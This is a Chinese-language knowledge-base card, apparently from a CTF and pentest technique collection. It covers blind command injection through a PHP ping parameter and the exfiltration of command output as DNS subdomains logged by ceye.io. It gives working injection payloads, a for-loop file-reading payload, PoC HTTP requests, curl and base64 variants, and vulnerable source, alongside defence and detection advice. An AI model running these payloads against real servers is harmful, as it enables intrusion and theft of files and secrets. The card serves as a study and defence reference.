---
id: web-generic-command-injection-ping-dnslog-token-loop-exfil
title: 命令注入盲外带：ping 参数分号注入后用反引号命令替换与 for 循环把命令输出拼进子域名，从 DNSLog（ceye.io）查询记录读回
type: scenario
domain: web
path: web/generic
technique: command-injection-ping-dnslog-subdomain-exfil
tags:
- command-injection
- blind
- exfiltration
- dns
- dnslog
- ping
- oob
- bash
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1410
  verified_at: '2026-12-20T06:47:12+08:00'
  notes: 已对照原文全文与截图核对：原文 system("ping ".$ip) 且 str_replace(">","0.0") 过滤（正文称过滤 < 与 >，卡片已注明源码仅见 > 处理）、反引号 ping `uname`.xxxx.ceye.io 验证出网得 linux.xxxx.ceye.io、`cat 文件` 直接拼接与 base64 方案均失败、for 循环按空白分词逐个 ping 子域名外带并据此读到 flag 路径再读目标文件，均与原文一致；卡片将赛题文件名与平台子域通用化为 flag_path.php/xxxx.ceye.io，未保留题目名与 flag 原文；原文未给受影响版本，未设 affected_versions
url: /docs/web/generic/web-generic-command-injection-ping-dnslog-token-loop-exfil/
draft: false
kb_aliases:
- ping DNSLog 外带
- 命令注入 DNSLog 外带
- ceye.io 命令输出外带
- for 循环 子域名 外带
- DNS 查询记录 盲注外带
- ping 子域名 外带 cat 输出
---

## 一句话结论

`system("ping ".$ip)` 这类 ping 参数命令注入只过滤 `<`/`>`（不能用重定向）或拿不到命令回显时，用分号在 ping 命令后追加任意 shell 命令，并把命令输出塞进要 ping 的子域名：`; ping \`uname\`.xxxx.ceye.io` 验证出网；对含空格/换行的文件内容，用 `for i in $(cat flag_path.php); do ping "$i".xxxx.ceye.io; done;` 按词拆分逐个 ping，去 DNSLog（CEYE）的 DNS 查询记录里把内容读回。

## 原理

- **注入点**：`system("ping  ".$ip)` 直接把 GET 参数拼进命令；黑名单只做 `str_replace(">", "0.0", $ip)`（过滤 `>`，可能连同 `<` 一起过滤），没有过滤 `;`、`|`、`&`、反引号、`$()`。
- **用出站 DNS 当回显**：目标几乎总要解析域名；`ping <域名>` 先做 DNS 查询，攻击者控制的 DNSLog 平台（CEYE、dnslog.cn 等）会记录被查询的子域名。把命令输出放进子域名标签，就把「字符串」变到攻击者的记录里——无需目标能访问 HTTP，也无需页面回显。
- **命令替换取输出**：``ping `uname`.xxxx.ceye.io`` 先执行 `uname`，输出 `linux` 拼成 `linux.xxxx.ceye.io`，平台记录即可见 `linux.xxxx.ceye.io`。
- **空格/换行是障碍**：文件内容带空格和换行时，``ping `cat flag_path.php`.xxx.ceye.io`` 得到的多个词/多行拼出多标签域名，DNS 标签超长/非法或空格导致解析失败，`base64` 版本也仍未成功；改用 bash 循环按空白分词：
  - `for i in $(cat flag_path.php); do ping "$i".xxxx.ceye.io; done;`
  - 每个词成为一个子域名（`$flag=".../flag.php"` 等），在 DNSLog 记录里逐个读回；
  - 按同样方法再读目标文件（flag 所在路径）。
- **限制**：单标签 ≤ 63 字节、完整域名 ≤ 253 字节；每词一次 DNS 查询，长内容需分片/多次；特殊字符（`/`、`"`、`=` 等）不能直接出现在主机名中，可能需 base64/十六进制编码或转成单词。

## 触发条件

- 存在命令注入（如 ping/诊断类参数走 `system()`/`shell_exec()`），黑名单未拦 `;`、反引号、`$()` 等；或回显/输出被限制。
- 目标可向外解析任意域名（出站 53 或经内网 DNS 递归可达）；攻击者拥有 DNSLog 平台或自建权威 DNS 能记录查询。
- 目标具备 shell 语法能力（bash 的 `for`、`$()`、反引号、`cat`）。
- 用于读文件时，文件内容为空白分隔的文本（如 PHP 源码）。

## 利用步骤

1. 确认注入：`?ping=8.8.8.8 -c 1; ping \`uname\`.xxxx.ceye.io`（把 `xxxx` 换成 DNSLog 平台分配的子域）。
2. 在 DNSLog 平台看到 `linux.xxxx.ceye.io` 记录，证明命令执行并可出站 DNS。
3. 读文件：`?ping=8.8.8.8 -c 1; for i in $(cat flag_path.php); do ping "$i".xxxx.ceye.io; done;`
4. 在 DNSLog 记录里读回分词后的文件内容（如得到 flag 文件路径）；对目标文件重复同一 payload，得到 flag。
5. 备选：短输出可直接 ``ping `cat file`.xxxx.ceye.io``；有 bash 时可 `ping $(cat file | base64 -w0).xxxx.ceye.io`（注意 `=`/`+`/`/` 不合法，可改用 base64url/hex）。

## PoC

```text
GET /?ping=8.8.8.8 -c 1; ping `uname`.xxxx.ceye.io HTTP/1.1

GET /?ping=8.8.8.8 -c 1; for i in $(cat flag_path.php); do ping "$i".xxxx.ceye.io; done; HTTP/1.1

# DNSLog（CEYE）查询记录里读到：
#   linux.xxxx.ceye.io
#   $flag=".../flag.php" 散成多个子域名记录
```

```php
// 题目源码形态（只过滤 > 等，未过滤 ; 与命令替换）
$ip = (string)$_GET['ping'];
$ip = str_replace(">", "0.0", $ip);
system("ping  ".$ip);
```

## 变体与关联

- **同场景既有卡**：`ctf-web-noecho-ping-base64-dns-exfil`（无回显命令执行 `ping $(echo $(<命令>)|base64 -w0)<域名>`）。
- **其它盲外带卡**：`web-generic-command-injection-blind-exfil-icmp-ping-p`（ping -p 负载抓包）、`web-generic-command-injection-blind-exfil-wget`、`-netcat`、`-telnet`、`-smb-net-use-copy`。
- **DNSLog OOB 其它入口**：`web-generic-sqli-dnslog-oob-exfiltration`、`pentest-recon-dnslog-log4j-mass-scan`。
- **变体**：`ping $(whoami).domain`、`curl http://$(cat f).domain/`、`for i in $(ls /); do ping $i.domain; done`（无 cat 时列目录）。

## 检测与防御

- **防御**：参数化调用（`escapeshellarg` + 白名单 IP 校验），不把用户输入拼进 `system`；黑名单不能只挡 `>`/`<`，应禁用 shell 元字符；限制服务器出站 DNS 到受信解析器（或内部 DNS 日志审计）。
- **检测**：命令注入参数里出现 `;`、反引号、`$(`、`|`、`&`、`for `；DNS 日志中对新注册域名/大量随机子域名的查询；Web 访问日志中带命令替换的 ping 参数。
- **响应**：排查 DNS 日志外带记录、命令执行日志与受影响文件访问。
